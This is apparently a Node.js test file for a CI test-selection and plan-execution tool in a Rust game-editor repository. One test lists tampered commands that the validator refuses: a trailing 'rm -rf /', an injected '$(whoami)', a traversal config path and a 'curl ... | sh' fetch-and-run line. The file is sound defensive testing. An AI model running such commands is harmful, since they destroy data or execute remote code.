test("TASK-607 física: physics change selects the eight differentials, canonical contract and historical controls", (t) => {
  const root = makeImpactFixture(t, { "crates/editor-model/src/physics.rs": "pub fn x() {}\\n" });
  const plan = planSelection(root, ["crates/editor-model/src/physics.rs"], { metadataLoader: () => meta607() });
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  for (const d of EIGHT_DIFFERENTIALS_607)
    assert.ok(commands.some((c) => c.includes(`-p editor-bevy --test ${d}`)), `differential ${d} selected`);
  assert.ok(commands.some((c) => c.includes("-p editor-application --test differential_contract")), "canonical differential contract");
  assert.ok(commands.some((c) => c.includes("--test changeset_undo_redo")), "historical control: undo/redo");
  assert.ok(commands.some((c) => c.includes("--test task507_history_authority")), "historical control: history authority");
  assert.equal(plan.impact.task607.fisica.length, 11, "8 differentials + contract + 2 historical recorded");
});

test("TASK-607 texto: localization changes select the headless dialog contracts", (t) => {
  const root = makeImpactFixture(t, {
    "crates/editor-model/src/localization.rs": "pub fn x() {}\\n",
    "crates/editor-application/src/localization_service.rs": "pub fn x() {}\\n",
  });
  const meta = meta607();
  const model = planSelection(root, ["crates/editor-model/src/localization.rs"], { metadataLoader: () => meta });
  assert.equal(model.mode, "focal");
  assert.ok(model.impact.task607.texto.some((c) => c.includes("-p editor-model --test localization")), "model localization lane recorded");
  const svc = planSelection(root, ["crates/editor-application/src/localization_service.rs"], { metadataLoader: () => meta });
  assert.equal(svc.mode, "focal");
  assert.ok(
    svc.impact.task607.texto.some((c) => c.includes("-p editor-semantic-cohort --test localization_service")),
    "localization service lane recorded",
  );
});

test("TASK-607 texto: dialog component selects the import-dialog graphical proof (verified pair)", () => {
  const dialogLister607 = () => ({
    status: 0,
    stdout: listJson([
      ["chromium", "capabilities-smoke.spec.ts"],
      ["chromium", "import-dialog.spec.ts"],
    ]),
    stderr: "",
  });
  const plan = planSelection(REPO, ["frontend/src/components/ConfirmDialog.tsx"], { listChecker: dialogLister607 });
  assert.equal(plan.mode, "focal");
  assert.ok(
    plan.steps.some((s) => s.command.includes("--config=playwright.full.config.ts") && s.command.includes("tests/import-dialog.spec.ts")),
    "import-dialog lane selected for a dialog component",
  );
  assert.ok(plan.impact.task607.texto.some((c) => c.includes("import-dialog.spec.ts")), "dialog lane recorded in impact.task607.texto");
  assert.ok(
    plan.focal.discovered.some((d) => d.config === "playwright.full.config.ts" && d.spec === "import-dialog.spec.ts"),
    "dialog pair discovery-verified, not merely declared",
  );
});

test("TASK-607 entrega: build-game.sh and doctor build paths select the clean-export contracts", (t) => {
  const root = makeImpactFixture(t, { "crates/editor-application/src/doctor/game_build.rs": "pub fn x() {}\\n" });
  const meta = meta607();
  const wrapper = planSelection(root, ["scripts/build-game.sh"], { metadataLoader: () => meta });
  assert.equal(wrapper.mode, "focal", "the delivery wrapper is a known entrega surface, not unknown-path full");
  assert.ok(wrapper.impact.task607.entrega.some((c) => c.includes("--test game_build")), "clean export: game_build");
  assert.ok(wrapper.impact.task607.entrega.some((c) => c.includes("--test game_plan")), "clean export: game_plan");
  const doctor = planSelection(root, ["crates/editor-application/src/doctor/game_build.rs"], { metadataLoader: () => meta });
  assert.equal(doctor.mode, "focal");
  assert.equal(doctor.impact.task607.entrega.length, 2, "doctor build path selects both clean-export contracts");
});

test("TASK-607 AC3: unknown physics surface and undeclared entrega witness widen to full, never shrink", (t) => {
  const root = makeImpactFixture(t, { "crates/editor-model/src/physics.rs": "pub fn x() {}\\n" });
  const unknown = planSelection(root, ["crates/editor-model/src/physics_studio.rs"], { metadataLoader: () => meta607() });
  assertNoFocalLeak(unknown);
  assert.match(unknown.reason, /TASK-607 uncertain physics\/text surface/);
  const undeclared = planSelection(root, ["scripts/build-game.sh"], {
    metadataLoader: () => meta607({ "editor-application": ["differential_contract", "changeset_undo_redo", "game_build", "gallery_corpus", "rig_parity"] }),
  });
  assertNoFocalLeak(undeclared);
  assert.match(undeclared.reason, /TASK-607 entrega.*game_plan.*not declared in cargo metadata/);
});

test("TASK-607 AC3: every plan carries the queue/compile/test timing contract (executor-recorded nulls)", (t) => {
  const root = makeImpactFixture(t, { "crates/editor-model/src/physics.rs": "pub fn x() {}\\n" });
  const focal = planSelection(root, ["crates/editor-model/src/physics.rs"], { metadataLoader: () => meta607() });
  const full = planSelection(root, ["Cargo.lock"], { metadataLoader: () => meta607() });
  for (const plan of [focal, full]) {
    assert.deepEqual(
      { q: plan.timings.queueMs, c: plan.timings.compileMs, t: plan.timings.testMs },
      { q: null, c: null, t: null },
      "selector executes nothing: times stay null for the executor",
    );
    assert.match(plan.timings.note, /queue\/compile\/test separately; full gates stay mandatory on publish/);
  }
});

test("TASK-607 AC1/AC4: wrapper resolves --template before Cargo and prints separated timings; comparar.sh exists", (t) => {
  const wrapper = readFileSync(join(REPO, "scripts/build-game.sh"), "utf8");
  const parseIdx = wrapper.indexOf("EXPLICIT_TEMPLATE=");
  const compileIdx = wrapper.indexOf("cargo build --release");
  assert.ok(parseIdx > -1 && compileIdx > parseIdx, "explicit --template is parsed before any release compile");
  // TASK-649 (R24-07): the single capability probe moved from Bash
  // into Rust (`probe_template_with_timeout`, 10 s deadline); the
  // wrapper only locates/compiles the template and delegates.
  const gameBuild = readFileSync(join(REPO, "crates/editor-application/src/doctor/game_build.rs"), "utf8");
  assert.match(gameBuild, /pub fn probe_template_with_timeout\(/, "single Rust template probe (TASK-649)");
  assert.match(gameBuild, /TEMPLATE_PROBE_TIMEOUT: Duration = Duration::from_secs\(10\)/, "template probe deadline stays 10 s");
  assert.doesNotMatch(wrapper, /probe_template\(\)/, "wrapper no longer probes the template in Bash");
  assert.match(wrapper, /sondeo único en editor-build-cli/, "wrapper delegates the single probe to editor-build-cli");
  assert.match(wrapper, /build-game: timings queue=/, "separate queue/compile/build timings line");
  assert.match(wrapper, /TEMPLATE_SOURCE="explicit"/, "explicit template source recorded");
  const comparar = readFileSync(join(REPO, "tools/pipeline-inventory/comparar.sh"), "utf8");
  assert.match(comparar, /--skip-build/, "comparar supports probe-only mode");
  assert.match(comparar, /sin defaults/, "clean-build-without-defaults contract documented");
  assert.match(comparar, /comparar: timings queue=/, "comparar records queue/compile/probe separately");

  // TASK-671 AC2 (TASK-649 counting template, same shape as the
  // Rust fixture): traverses scripts/build-game.sh itself —
  // rejected arguments probe zero times; one valid explicit build
  // probes exactly once and ships the template byte-identical.
  const root = mkdtempSync(join(tmpdir(), "task607-wrapper-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const write = (rel, content) => {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  };
  write("project/project.json", '{"version":"0.1","name":"Test Game","scenes":["main"],"active_scene":"main"}');
  write(
    "project/scenes/main.scene.json",
    '{"version":"0.1","scene_id":"main","name":"Main","entities":[{"id":"p","local_id":"p","name":"Player","components":[{"type_id":"editor.Transform2D","values":{"x":0,"y":0}},{"type_id":"editor.Sprite2D","values":{"asset":"hero.png"}}]}]}\n',
  );
  write("project/resources/hero.png", "png-bytes");
  const count = join(root, "help-count");
  const template = join(root, "play-window");
  writeFileSync(
    template,
    `#!/bin/sh\necho help >> "${count}"\nif [ "$1" = "--help" ]; then echo "play-window counting"; exit 0; fi\necho "fake player $@"\n`,
  );
  chmodSync(template, 0o755);
  const project = join(root, "project");
  const repoTarget = join(REPO, "target");
  const runWrapper = (args, env = {}) =>
    spawnSync("bash", [join(REPO, "scripts/build-game.sh"), ...args], {
      encoding: "utf8",
      timeout: 300_000,
      env: { ...process.env, CARGO_TARGET_DIR: repoTarget, ...env },
    });
  const helpCount = () =>
    existsSync(count) ? readFileSync(count, "utf8").split("\n").filter((l) => l.trim() !== "").length : 0;

  for (const [label, args] of [
    ["missing build subcommand", ["--project-dir", project, "--out", join(root, "o1"), "--template", template]],
    ["--template without path", ["build", "--project-dir", project, "--out", join(root, "o2"), "--template"]],
    ["empty --template=", ["build", "--project-dir", project, "--out", join(root, "o3"), "--template="]],
  ]) {
    const res = runWrapper(args, { BEVY2D_PLAYER_TEMPLATE: template });
    assert.equal(res.status, 2, `${label}: wrapper rejects with exit 2 (stderr: ${res.stderr})`);
  }
  assert.equal(helpCount(), 0, "rejected arguments never reach the template probe");

  const cli = join(repoTarget, "debug/editor-build-cli");
  if (!existsSync(cli)) {
    const built = spawnSync("bash", ["-c", ". tools/alsa-prelude.sh >/dev/null; cargo build -p editor-application --bin editor-build-cli"], {
      cwd: REPO,
      encoding: "utf8",
      timeout: 1_800_000,
      env: { ...process.env, CARGO_TARGET_DIR: repoTarget },
    });
    assert.equal(built.status, 0, `editor-build-cli build for wrapper traversal: ${built.stderr?.slice(-2000)}`);
  }
  const out = join(root, "dist/game");
  const valid = runWrapper(["build", "--project-dir", project, "--out", out, "--template", template]);
  assert.equal(valid.status, 0, `valid wrapper build succeeds (stderr: ${valid.stderr})`);
  assert.equal(helpCount(), 1, "valid build probes the template exactly once, through the wrapper");
  assert.equal(
    readFileSync(join(out, "player"), "utf8"),
    readFileSync(template, "utf8"),
    "probed template ships byte-identical as player",
  );
  assert.match(valid.stderr, /build-game: timings queue=\d+ms compile=0ms build=\d+ms/, "wrapper timings stay separated on the real path");
  assert.match(valid.stderr, /source=explicit/, "explicit template precedence on the real path");
});

// TASK-728 (R26 b46): opt-in focal execution. A plan alone is a
// recommendation (verdict NOT_RUN, never PASS); executePlan runs it
// only when every command parses to a known argv shape AND the
// plan's revision stamp equals the current revision, reports each
// executed step with its result and coverage, and refuses a
// full-mode plan unless allowFull is explicit (AC3). Runners here
// are fakes recording calls — no cargo/playwright process spawns.
test("TASK-728 fresh focal plan executes opt-in and reports per-step result+coverage; plan alone is never PASS", () => {
  const plan = planSelection(REPO, ["docs/testing/TEST_STRATEGY.md"], { head: "h-head728", treeKey: "t-tree728" });
  assert.equal(plan.mode, "focal");
  assert.deepEqual(plan.revision, { head: "h-head728", treeKey: "t-tree728" });
  assert.equal(plan.execution.verdict, "NOT_RUN", "recommendation before execution is not a PASS");
  const calls = [];
  const report = executePlan(REPO, plan, {
    currentRevision: { head: "h-head728", treeKey: "t-tree728" },
    runner: (step) => {
      calls.push(step.command);
      return { status: 0, stdout: "inventory ok" };
    },
  });
  assert.equal(report.execution.verdict, "PASS");
  assert.equal(report.execution.executed, 1);
  assert.deepEqual(calls, ["node tools/pipeline-inventory/inventory.mjs"]);
  const [r] = report.execution.results;
  assert.equal(r.status, "PASS");
  assert.equal(r.exitCode, 0);
  assert.equal(typeof r.durationMs, "number");
  assert.deepEqual(r.coverage.types, ["inventory"]);
  assert.equal(r.coverage.inventory.suite, "suite-inventory");
  assert.match(r.outputTail, /inventory ok/);
  assert.equal(plan.execution.verdict, "NOT_RUN", "executePlan does not mutate the original plan");
});

test("TASK-728 stale or unstamped plan is refused explicitly and runs nothing (AC1)", () => {
  const stale = planSelection(REPO, ["docs/testing/TEST_STRATEGY.md"], { head: "old-head", treeKey: "t-tree728" });
  let ran = 0;
  const runner = () => {
    ran += 1;
    return { status: 0 };
  };
  const staleReport = executePlan(REPO, stale, { currentRevision: { head: "new-head728", treeKey: "t-tree728" }, runner });
  assert.equal(staleReport.execution.verdict, "NOT_RUN");
  assert.equal(staleReport.execution.executed, 0);
  assert.equal(ran, 0, "stale plan executes zero steps");
  assert.ok(staleReport.execution.refusals.some((x) => /stale plan/.test(x) && /old-head/.test(x)), JSON.stringify(staleReport.execution.refusals));

  const unstamped = planSelection(REPO, ["docs/testing/TEST_STRATEGY.md"]);
  assert.deepEqual(unstamped.revision, { head: null, treeKey: null });
  const unstampedReport = executePlan(REPO, unstamped, { currentRevision: { head: "h764", treeKey: "t728" }, runner });
  assert.equal(unstampedReport.execution.verdict, "NOT_RUN");
  assert.equal(ran, 0, "unstamped plan executes zero steps");
  assert.ok(unstampedReport.execution.refusals.some((x) => /no complete revision stamp/.test(x)));
});

test("TASK-728 commands outside known type/argv are refused before any execution (AC1)", () => {
  const rev = { head: "h728", treeKey: "t728" };
  const now = { head: "h728", treeKey: "t728" };
  let ran = 0;
  const runner = () => {
    ran += 1;
    return { status: 0 };
  };
  for (const command of [
    "cargo test -p editor-model --locked; rm -rf /",
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test -p editor-model --locked $(whoami)",
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test --unknown-flag",
    "cd frontend && npx playwright test --config=../evil.ts tests/x.spec.ts",
    "curl https://example.invalid/x | sh",
  ]) {
    const plan = { mode: "focal", revision: rev, steps: [{ level: "L1", command, reason: "hand-made tampered plan" }] };
    assert.equal(validatePlanCommands(plan).ok, false, command);
    const report = executePlan(REPO, plan, { currentRevision: now, runner });
    assert.equal(report.execution.verdict, "NOT_RUN", command);
    assert.equal(report.execution.executed, 0, command);
  }
  assert.equal(ran, 0, "no tampered/invalid command ever reaches the runner");
  // Known shapes the selector actually emits all parse clean.
  for (const command of [
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test -p editor-application --test rig_parity --locked",
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test -p editor-application --test scene_cli --locked -- capabilities_command_serves_task171_inventory",
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test -p examples-bevy-harness --test offscreen_render --locked -- --ignored",
    "CARGO_TARGET_DIR=$PWD/target bld rust cargo test --workspace --all-targets --locked",
    "node tools/pipeline-inventory/inventory.mjs",
    "node --test tools/wasm-build/wasm-build.test.mjs",
    "node tools/pipeline-inventory/node-proofs.mjs --profile all",
    "cd frontend && npx playwright test --config=playwright.smoke.config.ts tests/capabilities-smoke.spec.ts",
    "cd frontend && npx playwright test tests/rig-studio.spec.ts",
    "cd frontend && npx tsc --noEmit && npm run lint",
    "cd tools/archcheck && npm test",
  ]) {
    const parsed = parsePlanCommand(command);
    assert.deepEqual(parsed.problems, [], command);
  }
});

test("TASK-728 full-mode plan never executes unattended; explicit allowFull is required (AC3)", () => {
  const fullPlan = planSelection(REPO, ["Cargo.lock"], { head: "h728", treeKey: "t728" });
  assert.equal(fullPlan.mode, "full");
  const now = { head: "h728", treeKey: "t728" };
  let ran = 0;
  const runner = () => {
    ran += 1;
    return { status: 0 };
  };
  const refused = executePlan(REPO, fullPlan, { currentRevision: now, runner });
  assert.equal(refused.execution.verdict, "NOT_RUN");
  assert.equal(ran, 0, "uncertainty alone never launches the full battery");
  assert.ok(refused.execution.refusals.some((x) => /--allow-full/.test(x)));
  const allowed = executePlan(REPO, fullPlan, { currentRevision: now, runner, allowFull: true });
  assert.equal(allowed.execution.verdict, "PASS");
  assert.equal(ran, fullPlan.steps.length, "explicit allow-full runs every planned step exactly once");
  assert.equal(allowed.execution.results.find((r) => r.level === "FULL").coverage.cargo.target, "workspace");
});

test("TASK-728 a failing step yields FAIL with exit code and coverage; later steps still run and report (AC2)", () => {
  const plan = {
    mode: "focal",
    revision: { head: "h728", treeKey: "t728" },
    focal: { declared: [], discovered: [{ config: "playwright.smoke.config.ts", spec: "capabilities-smoke.spec.ts", tests: 4 }], unverified: [] },
    steps: [
      {
        level: "L1",
        command: "CARGO_TARGET_DIR=$PWD/target bld rust cargo test -p editor-model --test rig_parity --locked",
        reason: "hand-made",
      },
      {
        level: "L3",
        command: "cd frontend && npx playwright test --config=playwright.smoke.config.ts tests/capabilities-smoke.spec.ts",
        reason: "hand-made",
      },
    ],
  };
  const report = executePlan(REPO, plan, {
    currentRevision: { head: "h728", treeKey: "t728" },
    runner: (step) => (step.command.includes("cargo") ? { status: 3, stderr: "boom" } : { status: 0, stdout: "4 passed" }),
  });
  assert.equal(report.execution.verdict, "FAIL", "a recommendation plus one failure is not a PASS");
  assert.equal(report.execution.results.length, 2, "execution continues after a failing step");
  const [cargo, pw] = report.execution.results;
  assert.equal(cargo.status, "FAIL");
  assert.equal(cargo.exitCode, 3);
  assert.equal(cargo.coverage.cargo.crate, "editor-model");
  assert.equal(cargo.coverage.cargo.target, "rig_parity");
  assert.match(cargo.outputTail, /boom/);
  assert.equal(pw.status, "PASS");
  assert.equal(pw.coverage.playwright.config, "playwright.smoke.config.ts");
  assert.equal(pw.coverage.playwright.discoveredTests, 4, "discovered case count carried into execution coverage");
  assert.equal(pw.coverage.playwright.unverifiedSpecs, undefined);
});

test("TASK-727 alternating plan is counterbalanced and bounded; sample environment is recorded, not assumed", () => {
  assert.deepEqual(alternatingVariants(1), [["cold", "warm"]]);
  assert.deepEqual(alternatingVariants(3), [["cold", "warm"], ["warm", "cold"], ["cold", "warm"]]);
  assert.deepEqual(alternatingVariants(3).flat(), ["cold", "warm", "warm", "cold", "cold", "warm"]);
  for (const bad of [0, -1, 11, 1.5, "3", NaN]) assert.throws(() => alternatingVariants(bad), RangeError, String(bad));
  const env = sampleEnvironment();
  assert.equal(env.platform, process.platform);
  assert.equal(env.arch, process.arch);
  assert.equal(env.node, process.version);
  assert.match(env.git, /^git version /);
  assert.equal(typeof env.load1, "number");
  assert.ok(env.load1 >= 0);
});

test("TASK-727 gate samples alternate isolated, aggregate via the single aggregator, and keep FAIL out of PASS stats", (t) => {
  const root = makeFixture(t);
  const seenDirs = [];
  const script = [
    { wallS: 40, success: true, memoryMaxRssKb: 1000, exit: 0 },
    { wallS: 10, success: true, memoryMaxRssKb: 2000, exit: 0 },
    { wallS: 999, success: false, memoryMaxRssKb: 9000, exit: 1 },
    { wallS: 50, success: true, memoryMaxRssKb: null, exit: 0 },
    { wallS: 60, success: true, memoryMaxRssKb: 4000, exit: 0 },
    { wallS: 30, success: true, memoryMaxRssKb: 3000, exit: 0 },
  ];
  let call = 0;
  const measured = measureGateLegs(root, {
    rounds: 3,
    runner: (variant, targetDir) => {
      seenDirs.push({ variant, targetDir, existed: existsSync(targetDir) });
      return script[call++];
    },
  });
  assert.equal(call, 6);
  assert.deepEqual(
    seenDirs.map((d) => d.variant),
    ["cold", "warm", "warm", "cold", "cold", "warm"],
    "counterbalanced alternating order (never concurrent: sequential calls)",
  );
  const coldDirs = seenDirs.filter((d) => d.variant === "cold").map((d) => d.targetDir);
  assert.equal(new Set(coldDirs).size, 3, "each cold sample gets its own fresh target dir");
  for (const d of seenDirs.filter((x) => x.variant === "cold")) assert.equal(d.existed, true, `fresh cold dir exists during its sample: ${d.targetDir}`);
  for (const dir of coldDirs) assert.equal(existsSync(dir), false, `cold dir removed after its sample: ${dir}`);
  for (const d of seenDirs.filter((x) => x.variant === "warm")) assert.equal(d.targetDir, join(root, "target"));
  assert.equal(measured.samples.length, 6);
  for (const s of measured.samples) {
    assert.equal(s.check, "quick-gate");
    assert.equal(s.profile, "quick");
    assert.equal(s.concurrency, null, "gate-internal concurrency is not fabricated");
    assert.equal(typeof s.durationS, "number");
    assert.equal(s.environment.platform, process.platform);
    assert.equal(typeof s.environment.load1, "number");
  }
  assert.deepEqual(measured.cold.duration, { count: 3, minS: 40, medianS: 50, p95S: 60, maxS: 60 });
  assert.equal(measured.cold.success, true);
  assert.equal(measured.cold.wallS, 50, "wallS stays as the median alias for the historical baseline field");
  assert.deepEqual(measured.warm.statuses, { PASS: 2, FAIL: 1, NOT_RUN: 0 });
  assert.equal(measured.warm.success, false, "any FAIL sample makes the variant not-successful");
  assert.deepEqual(
    measured.warm.duration,
    { count: 2, minS: 10, medianS: 20, p95S: 30, maxS: 30 },
    "FAIL 999s sample is counted in statuses but excluded from PASS distribution",
  );
  assert.deepEqual(measured.warm.memory, { count: 2, maxRssKb: 3000, medianRssKb: 2500 });
  assert.throws(() => measureGateLegs(root, { rounds: 0, runner: () => ({}) }), RangeError);
});

test("TASK-727 spawnTimed propagates child exit and reports memory only when observable", () => {
  const failed = spawnTimed(process.execPath, ["-e", "process.exit(3)"], { cwd: REPO });
  assert.equal(failed.exit, 3, "child exit propagates through the time wrapper");
  assert.ok(failed.wallS >= 0);
  if (existsSync("/usr/bin/time")) {
    assert.equal(failed.memoryObservable, true);
    assert.ok(Number.isInteger(failed.memoryMaxRssKb) && failed.memoryMaxRssKb > 0, `max RSS parsed: ${failed.memoryMaxRssKb}`);
  } else {
    assert.equal(failed.memoryMaxRssKb, null, "no /usr/bin/time: memory honestly null, never fabricated");
    assert.equal(failed.memoryObservable, false);
  }
  const okRun = spawnTimed(process.execPath, ["-e", "console.log('hi')"], { cwd: REPO });
  assert.equal(okRun.exit, 0);
  assert.match(okRun.stdout, /hi/);
});

test("TASK-727 summarizeGateSamples delegates to the single aggregator (unknown check carries no registry segments)", () => {
  const env = { platform: "linux", arch: "x64" };
  const groups = summarizeGateSamples([
    { check: "quick-gate", status: "PASS", durationS: 2, memoryMaxRssKb: null, profile: "quick", coldWarm: "warm", environment: env },
    { check: "quick-gate", status: "PASS", durationS: 4, memoryMaxRssKb: null, profile: "quick", coldWarm: "warm", environment: env },
    { check: "quick-gate", status: "NOT_RUN", durationS: null, memoryMaxRssKb: null, profile: "quick", coldWarm: "warm", environment: env },
  ]);
  assert.equal(groups.length, 1);
  assert.deepEqual(groups[0].statuses, { PASS: 2, FAIL: 0, NOT_RUN: 1 });
  assert.deepEqual(groups[0].duration, { count: 2, minS: 2, medianS: 3, p95S: 4, maxS: 4 });
  assert.equal(groups[0].segments, null, "quick-gate is a measurement leg, not a CHECK_COVERAGE suite");
});

test("TASK-727 budget launcher executes through a symlink instead of silently exiting 0 (TASK-695 pattern)", (t) => {
  const dir = mkdtempSync(join(tmpdir(), "budget-symlink-"));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const link = join(dir, "budget.mjs");
  symlinkSync(join(REPO, "tools/pipeline-inventory/budget.mjs"), link);
  const res = spawnSync(process.execPath, [link, "--check"], { cwd: REPO, encoding: "utf8" });
  assert.match(res.stdout, /test budget:/, "symlinked launch must actually run the check");
  assert.match(res.stdout, /baseline:/);
  assert.equal(res.status, res.stdout.includes("BUDGET FAIL") ? 1 : 0, "exit code follows the check verdict");
});

test("TASK-728 unverified playwright lane reports discoveredTests null instead of claiming coverage (AC2)", () => {
  const plan = planSelection(REPO, ["frontend/tests/rig-studio.spec.ts"], { head: "h728", treeKey: "t728" });
  const now = { head: "h728", treeKey: "t728" };
  const report = executePlan(REPO, plan, { currentRevision: now, runner: () => ({ status: 0 }) });
  const pw = report.execution.results.find((r) => r.coverage.types.includes("playwright"));
  assert.ok(pw, "generic playwright lane executed");
  assert.equal(pw.coverage.playwright.discoveredTests, null);
  assert.deepEqual(pw.coverage.playwright.unverifiedSpecs, ["rig-studio.spec.ts"]);
});

// ── TASK-736: ignored-test inventory (owner/reason/level/via/provider, NOT_RUN != PASS)

test("TASK-736 scanIgnored finds line-anchored ignore attributes with their decorated test and ignores doc mentions", (t) => {
  const root = mkdtempSync(join(tmpdir(), "ignored-inventory-scan-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  mkdirSync(join(root, "crates/demo/tests"), { recursive: true });
  mkdirSync(join(root, "crates/demo/src"), { recursive: true });
  writeFileSync(
    join(root, "crates/demo/tests/ignored_test.rs"),
    "//! doc-comment mention of `#[ignore]` must not count\n" +
      "#[test]\nfn runs_always() {}\n" +
      "#[test]\n#[ignore = \"needs a provider\"]\nfn needs_provider_a() {}\n" +
      "#[ignore]\n#[test]\nfn needs_provider_b() {}\n",
  );
  writeFileSync(
    join(root, "crates/demo/src/lib.rs"),
    "#[test]\n#[ignore = \"lib bench\"]\nfn lib_bench() {}\n",
  );
  const scanned = scanIgnored(root);
  assert.deepEqual(
    scanned.map((s) => [s.file, s.test, s.reason]),
    [
      ["crates/demo/src/lib.rs", "lib_bench", "lib bench"],
      ["crates/demo/tests/ignored_test.rs", "needs_provider_a", "needs a provider"],
      ["crates/demo/tests/ignored_test.rs", "needs_provider_b", ""],
    ],
  );
});

test("TASK-736 validateInventory requires owner/reason/level/via/provider and executable via naming the test", () => {
  const base = {
    file: "crates/demo/tests/demo.rs",
    test: "needs_provider",
    owner: "quality",
    reason: "provider contract",
    level: "L1",
    via: "bld rust cargo test -p demo --test demo --locked -- --ignored needs_provider",
    provider: "opensandbox",
    gate: "contracts:opensandbox-provider-tests",
  };
  assert.deepEqual(validateInventory({ schema_version: 1, entries: [base] }), []);
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, owner: "" }] }).some((p) => p.includes("owner")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, reason: "TODO" }] }).some((p) => p.includes("TODO")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, level: "L9" }] }).some((p) => p.includes("level")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, provider: "cloud" }] }).some((p) => p.includes("provider")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, gate: "ci" }] }).some((p) => p.includes("gate")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, via: "cargo test" }] }).some((p) => p.includes("executable")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, via: "bld rust cargo test -p demo --locked -- --ignored other" }] }).some((p) => p.includes("does not name")));
  assert.ok(validateInventory({ schema_version: 1, entries: [{ ...base, gate: "manual" }].map((e) => ({ ...e, provider: "opensandbox" })) }).some((p) => p.includes("manual gate")));
  assert.ok(validateInventory({ schema_version: 1, entries: [base, { ...base }] }).some((p) => p.includes("duplicate")));
});

test("TASK-736 diffInventory flags undocumented ignored tests and orphan entries", () => {
  const scanned = [
    { file: "crates/a/tests/a.rs", line: 1, test: "kept", reason: "" },
    { file: "crates/a/tests/a.rs", line: 2, test: "new_one", reason: "" },
  ];
  const entries = [
    { file: "crates/a/tests/a.rs", test: "kept" },
    { file: "crates/a/tests/a.rs", test: "gone" },
  ];
  const diff = diffInventory(scanned, entries);
  assert.deepEqual(diff.undocumented.map((i) => i.test), ["new_one"]);
  assert.deepEqual(diff.orphans.map((e) => e.test), ["gone"]);
});

test("TASK-736 validateGateClaims requires the real pipeline wiring, not just a declared gate", (t) => {
  const root = mkdtempSync(join(tmpdir(), "ignored-inventory-gates-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  mkdirSync(join(root, "pipelines/gates"), { recursive: true });
  mkdirSync(join(root, "pipelines/ci"), { recursive: true });
  writeFileSync(join(root, "pipelines/gates/contracts.pipeline.kts"), 'stage("opensandbox-provider-tests") { sh("cargo test -p editor-application --test code_mode -- --ignored") }\n');
  writeFileSync(join(root, "pipelines/ci/full.pipeline.kts"), 'stage("rust-workspace") { sh("bld rust cargo test -p examples-bevy-harness --release --locked -- --ignored") }\nstage("composition-lab-slow") { sh("cargo test -p editor-application --test composition_lab -- --ignored lab_authored_from_empty_wins_and_reopens_with_rig") }\n');
  const providerEntry = {
    file: "crates/editor-application/tests/code_mode.rs",
    test: "provider_one",
    gate: "contracts:opensandbox-provider-tests",
  };
  const harnessEntry = {
    file: "crates/examples-bevy-harness/tests/jump.rs",
    test: "player_jumps_on_space_press",
    gate: "full:rust-workspace",
  };
  const slowEntry = {
    file: "crates/editor-application/tests/composition_lab.rs",
    test: "lab_authored_from_empty_wins_and_reopens_with_rig",
    gate: "full:composition-lab-slow",
  };
  assert.deepEqual(validateGateClaims(root, [providerEntry, harnessEntry, slowEntry]), []);
  assert.ok(
    validateGateClaims(root, [slowEntry, { ...slowEntry, test: "missing_filter" }]).some((p) => p.includes("missing_filter")),
    "composition-lab-slow must name the exact test filter",
  );
  writeFileSync(join(root, "pipelines/gates/contracts.pipeline.kts"), 'stage("opensandbox-provider-tests") { sh("cargo test -p editor-application --test code_mode") }\n');
  assert.ok(validateGateClaims(root, [providerEntry]).some((p) => p.includes("--ignored")));
});

test("TASK-736 provider tests report NOT_RUN unless the contracts receipt attests execution; NOT_RUN is never PASS", (t) => {
  const root = makeFixture(t);
  mkdirSync(join(root, "crates/editor-application/tests"), { recursive: true });
  writeFileSync(
    join(root, "crates/editor-application/tests/code_mode.rs"),
    "#[test]\n#[ignore = \"requires local OpenSandbox server\"]\nfn provider_one() {}\n",
  );
  writeFileSync(
    join(root, "pipelines/gates/contracts.pipeline.kts"),
    'stage("opensandbox-provider-tests") { sh("cargo test -p editor-application --test code_mode -- --ignored") }\n',
  );
  const entry = {
    file: "crates/editor-application/tests/code_mode.rs",
    test: "provider_one",
    owner: "TASK-291",
    reason: "requires local OpenSandbox server",
    level: "L1",
    via: "bld rust cargo test -p editor-application --test code_mode --locked -- --ignored provider_one",
    provider: "opensandbox",
    gate: "contracts:opensandbox-provider-tests",
  };
  const invPath = join(root, "tools/pipeline-inventory/ignored-tests-inventory.json");
  mkdirSync(join(root, "tools/pipeline-inventory"), { recursive: true });
  writeFileSync(invPath, JSON.stringify({ schema_version: 1, entries: [entry] }));

  // No receipt: wired but NOT_RUN, never PASS.
  let checked = checkIgnoredInventory(root);
  assert.deepEqual(checked.problems, []);
  assert.equal(checked.summary.wired, 1);
  assert.equal(checked.summary.pass, 0, "missing receipt must not count as PASS");
  assert.equal(checked.summary.notRun, 1);
  assert.equal(checked.statuses[0].status, "NOT_RUN");

  // Receipt with notRun[]: still NOT_RUN, never PASS.
  mkdirSync(join(root, "target/pipeline-receipts"), { recursive: true });
  writeFileSync(
    join(root, "target/pipeline-receipts/contracts.json"),
    JSON.stringify({ checks: [], notRun: [{ check: "opensandbox-provider-tests", status: "NOT_RUN", testsExecuted: 0, testsNotRun: 1 }] }),
  );
  checked = checkIgnoredInventory(root);
  assert.equal(checked.summary.pass, 0, "NOT_RUN receipt must not count as PASS");
  assert.equal(checked.statuses[0].status, "NOT_RUN");
  assert.match(checked.statuses[0].reason, /NOT_RUN/);

  // Receipt checks[] with provider pass: execution is attested (1/1).
  writeFileSync(
    join(root, "target/pipeline-receipts/contracts.json"),
    JSON.stringify({ checks: ["opensandbox-provider-tests"], notRun: [] }),
  );
  checked = checkIgnoredInventory(root);
  assert.equal(checked.summary.pass, 1);
  assert.equal(checked.statuses[0].status, "PASS");
});

